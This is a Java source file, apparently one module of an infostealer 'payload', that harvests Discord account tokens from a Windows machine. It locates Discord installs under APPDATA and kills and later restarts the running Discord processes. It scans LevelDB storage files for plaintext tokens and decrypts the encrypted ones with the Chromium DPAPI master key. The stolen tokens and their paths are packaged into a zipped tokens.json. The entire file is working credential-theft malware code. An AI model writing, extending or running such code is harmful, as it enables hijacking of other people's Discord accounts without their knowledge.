package dev.jbootstrap.payload.browser;

import java.io.BufferedOutputStream;
import java.io.IOException;
import java.io.OutputStream;
import java.nio.charset.StandardCharsets;
import java.nio.file.DirectoryStream;
import java.nio.file.Files;
import java.nio.file.Path;
import java.util.ArrayList;
import java.util.Base64;
import java.util.LinkedHashSet;
import java.util.List;
import java.util.Locale;
import java.util.Set;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import java.util.zip.CRC32;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

import dev.jbootstrap.payload.api.DevLog;
import dev.jbootstrap.payload.api.Json;

/**
 * Extract Discord desktop tokens from LevelDB ({@code Local Storage/leveldb}),
 * decrypting {@code dQw4w9WgXcQ:} AES-GCM blobs via Chromium {@code Local State} DPAPI key.
 * Output: {@code tokens.json} for {@code clients/Discord/}.
 */
final class DiscordTokenExport {

    private static final String LOG = "discord-token";

    /** Encrypted token marker used by Discord desktop (Chromium safe storage). */
    private static final Pattern ENC_BLOB = Pattern.compile("dQw4w9WgXcQ:([A-Za-z0-9+/=]+)");

    private static final Pattern PLAIN_TOKEN = Pattern.compile(
            "(?:mfa\\.[A-Za-z0-9_-]{80,}|[A-Za-z0-9_-]{23,28}\\.[A-Za-z0-9_-]{5,7}\\.[A-Za-z0-9_-]{25,110})");

    private static final List<DiscordInstall> INSTALLS = List.of(
            new DiscordInstall("Discord", "Discord"),
            new DiscordInstall("discordcanary", "Discord Canary"),
            new DiscordInstall("discordptb", "Discord PTB"),
            new DiscordInstall("discorddevelopment", "Discord Development"));

    private DiscordTokenExport() {}

    private record DiscordInstall(String folder, String displayName) {}

    private record FoundToken(String token, String client, String source, String path) {}

    record ZipResult(boolean ok, Path zipFile, ClientAppInfo info) {}

    static boolean exists() {
        String appData = System.getenv("APPDATA");
        if (appData == null || appData.isBlank()) {
            return false;
        }
        for (DiscordInstall inst : INSTALLS) {
            Path leveldb = Path.of(appData, inst.folder(), "Local Storage", "leveldb");
            if (Files.isDirectory(leveldb)) {
                return true;
            }
        }
        return false;
    }

    static void killDiscord() {
        for (String exe : List.of(
                "Discord.exe",
                "DiscordCanary.exe",
                "DiscordPTB.exe",
                "DiscordDevelopment.exe")) {
            ChromeProcessKill.killProcess(exe);
        }
    }

    /** Which Discord flavors were running (folder names under %APPDATA% / Update roots). */
    static Set<String> runningFlavors() {
        Set<String> out = new LinkedHashSet<>();
        if (ChromeProcessKill.isRunning("Discord.exe")) {
            out.add("Discord");
        }
        if (ChromeProcessKill.isRunning("DiscordCanary.exe")) {
            out.add("discordcanary");
        }
        if (ChromeProcessKill.isRunning("DiscordPTB.exe")) {
            out.add("discordptb");
        }
        if (ChromeProcessKill.isRunning("DiscordDevelopment.exe")) {
            out.add("discorddevelopment");
        }
        return out;
    }

    static void restartDiscord(Set<String> wasRunning) {
        if (wasRunning == null || wasRunning.isEmpty()) {
            return;
        }
        String local = System.getenv("LOCALAPPDATA");
        if (local == null || local.isBlank()) {
            DevLog.warn(LOG, "Discord restart: LOCALAPPDATA missing");
            return;
        }
        for (String folder : wasRunning) {
            Path update = Path.of(local, folder, "Update.exe");
            if (Files.isRegularFile(update)) {
                String processStart = switch (folder.toLowerCase(Locale.ROOT)) {
                    case "discordcanary" -> "DiscordCanary.exe";
                    case "discordptb" -> "DiscordPTB.exe";
                    case "discorddevelopment" -> "DiscordDevelopment.exe";
                    default -> "Discord.exe";
                };
                if (ChromeProcessKill.launchDetached(update, "--processStart", processStart)) {
                    DevLog.info(LOG, "restarted " + folder + " via Update.exe");
                    continue;
                }
            }
            // Fallback: newest app-* Discord.exe
            Path exe = findDiscordExe(Path.of(local, folder));
            if (exe != null && ChromeProcessKill.launchDetached(exe)) {
                DevLog.info(LOG, "restarted " + folder + " → " + exe);
            } else {
                DevLog.warn(LOG, "Discord restart failed for " + folder);
            }
        }
    }

    private static Path findDiscordExe(Path root) {
        if (!Files.isDirectory(root)) {
            return null;
        }
        try (DirectoryStream<Path> ds = Files.newDirectoryStream(root, "app-*")) {
            Path best = null;
            for (Path app : ds) {
                Path exe = app.resolve("Discord.exe");
                if (!Files.isRegularFile(exe)) {
                    exe = app.resolve("DiscordCanary.exe");
                }
                if (!Files.isRegularFile(exe)) {
                    exe = app.resolve("DiscordPTB.exe");
                }
                if (!Files.isRegularFile(exe)) {
                    exe = app.resolve("DiscordDevelopment.exe");
                }
                if (Files.isRegularFile(exe)) {
                    if (best == null || app.getFileName().toString().compareTo(best.getParent().getFileName().toString()) > 0) {
                        best = exe;
                    }
                }
            }
            return best;
        } catch (Exception e) {
            return null;
        }
    }

    static ZipResult collect(Path outZip) {
        String appData = System.getenv("APPDATA");
        if (appData == null || appData.isBlank()) {
            return failZip(null, "APPDATA missing");
        }

        List<FoundToken> tokens = new ArrayList<>();
        List<String> paths = new ArrayList<>();
        for (DiscordInstall inst : INSTALLS) {
            Path root = Path.of(appData, inst.folder());
            Path leveldb = root.resolve("Local Storage").resolve("leveldb");
            Path localState = root.resolve("Local State");
            if (!Files.isDirectory(leveldb)) {
                continue;
            }
            paths.add(root.toAbsolutePath().toString());
            try {
                tokens.addAll(scanInstall(inst.displayName(), leveldb, localState));
            } catch (Exception e) {
                DevLog.warn(LOG, inst.displayName() + ": " + e.getMessage());
            }
        }

        // Dedupe by token value
        Set<String> seen = new LinkedHashSet<>();
        List<FoundToken> unique = new ArrayList<>();
        for (FoundToken t : tokens) {
            if (t.token() == null || t.token().isBlank()) {
                continue;
            }
            if (seen.add(t.token())) {
                unique.add(t);
            }
        }

        if (unique.isEmpty()) {
            return new ZipResult(
                    false,
                    null,
                    new ClientAppInfo(
                            "discord",
                            "Discord",
                            !paths.isEmpty(),
                            0,
                            0,
                            String.join("; ", paths),
                            paths.isEmpty() ? "Discord not found" : "no tokens decrypted"));
        }

        try {
            String json = buildTokensJson(unique);
            byte[] jsonBytes = json.getBytes(StandardCharsets.UTF_8);
            Files.createDirectories(outZip.getParent());
            try (OutputStream fos = Files.newOutputStream(outZip);
                    BufferedOutputStream bos = new BufferedOutputStream(fos);
                    ZipOutputStream zos = new ZipOutputStream(bos)) {
                zos.setMethod(ZipOutputStream.STORED);
                putStored(zos, "tokens.json", jsonBytes);
            }
            DevLog.info(LOG, "tokens=" + unique.size() + " → " + outZip);
            return new ZipResult(
                    true,
                    outZip,
                    new ClientAppInfo(
                            "discord",
                            "Discord",
                            true,
                            unique.size(),
                            jsonBytes.length,
                            String.join("; ", paths),
                            ""));
        } catch (Exception e) {
            DevLog.error(LOG, "zip failed: " + e.getMessage());
            try {
                Files.deleteIfExists(outZip);
            } catch (IOException ignored) {
                /* ignore */
            }
            return failZip(String.join("; ", paths), e.getMessage());
        }
    }

    private static ZipResult failZip(String path, String err) {
        return new ZipResult(
                false,
                null,
                new ClientAppInfo("discord", "Discord", path != null && !path.isBlank(), 0, 0,
                        path == null ? "" : path, err == null ? "error" : err));
    }

    private static List<FoundToken> scanInstall(String client, Path leveldb, Path localState)
            throws IOException {
        List<FoundToken> out = new ArrayList<>();
        List<Path> files = new ArrayList<>();
        try (DirectoryStream<Path> ds = Files.newDirectoryStream(leveldb)) {
            for (Path p : ds) {
                if (!Files.isRegularFile(p)) {
                    continue;
                }
                String name = p.getFileName().toString().toLowerCase();
                if (name.endsWith(".ldb") || name.endsWith(".log")) {
                    files.add(p);
                }
            }
        }
        for (Path file : files) {
            byte[] data;
            try {
                data = Files.readAllBytes(file);
            } catch (IOException e) {
                DevLog.warn(LOG, "read " + file.getFileName() + ": " + e.getMessage());
                continue;
            }
            String asText = new String(data, StandardCharsets.ISO_8859_1);

            Matcher enc = ENC_BLOB.matcher(asText);
            while (enc.find()) {
                String b64 = enc.group(1);
                String tok = decryptBlob(b64, localState);
                if (tok != null && looksLikeToken(tok)) {
                    out.add(new FoundToken(
                            tok, client, "encrypted", file.toAbsolutePath().toString()));
                }
            }

            Matcher plain = PLAIN_TOKEN.matcher(asText);
            while (plain.find()) {
                String tok = plain.group();
                if (looksLikeToken(tok) && !tok.startsWith("dQw4w9WgXcQ")) {
                    out.add(new FoundToken(
                            tok, client, "plaintext", file.toAbsolutePath().toString()));
                }
            }
        }
        return out;
    }

    private static String decryptBlob(String b64, Path localState) {
        try {
            byte[] raw = Base64.getDecoder().decode(b64);
            // Discord tokens use v10 (DPAPI master key) — same as Chromium cookies/passwords
            String plain = ChromeOsCrypt.decryptSecret(raw, localState, null);
            if (plain == null) {
                return null;
            }
            plain = plain.trim();
            // Sometimes stored with quotes / JSON escapes
            if (plain.startsWith("\"") && plain.endsWith("\"") && plain.length() > 2) {
                plain = plain.substring(1, plain.length() - 1);
            }
            return plain;
        } catch (Exception e) {
            return null;
        }
    }

    private static boolean looksLikeToken(String tok) {
        if (tok == null || tok.length() < 50 || tok.length() > 200) {
            return false;
        }
        if (tok.startsWith("mfa.")) {
            return tok.length() >= 84;
        }
        // classic user token: xxx.yyy.zzz
        int d1 = tok.indexOf('.');
        int d2 = tok.indexOf('.', d1 + 1);
        return d1 > 0 && d2 > d1 && tok.indexOf('.', d2 + 1) < 0;
    }

    private static String buildTokensJson(List<FoundToken> tokens) {
        StringBuilder sb = new StringBuilder(256);
        sb.append('{');
        sb.append(Json.longField("updatedAt", System.currentTimeMillis())).append(',');
        sb.append(Json.intField("count", tokens.size())).append(',');
        sb.append("\"tokens\":[");
        for (int i = 0; i < tokens.size(); i++) {
            if (i > 0) {
                sb.append(',');
            }
            FoundToken t = tokens.get(i);
            sb.append('{');
            sb.append(Json.stringField("token", t.token())).append(',');
            sb.append(Json.stringField("client", t.client())).append(',');
            sb.append(Json.stringField("source", t.source())).append(',');
            sb.append(Json.stringField("path", t.path()));
            sb.append('}');
        }
        sb.append("]}");
        return sb.toString();
    }

    private static void putStored(ZipOutputStream zos, String name, byte[] data) throws IOException {
        ZipEntry entry = new ZipEntry(name);
        entry.setMethod(ZipEntry.STORED);
        entry.setSize(data.length);
        entry.setCompressedSize(data.length);
        CRC32 crc = new CRC32();
        crc.update(data);
        entry.setCrc(crc.getValue());
        zos.putNextEntry(entry);
        zos.write(data);
        zos.closeEntry();
    }
}
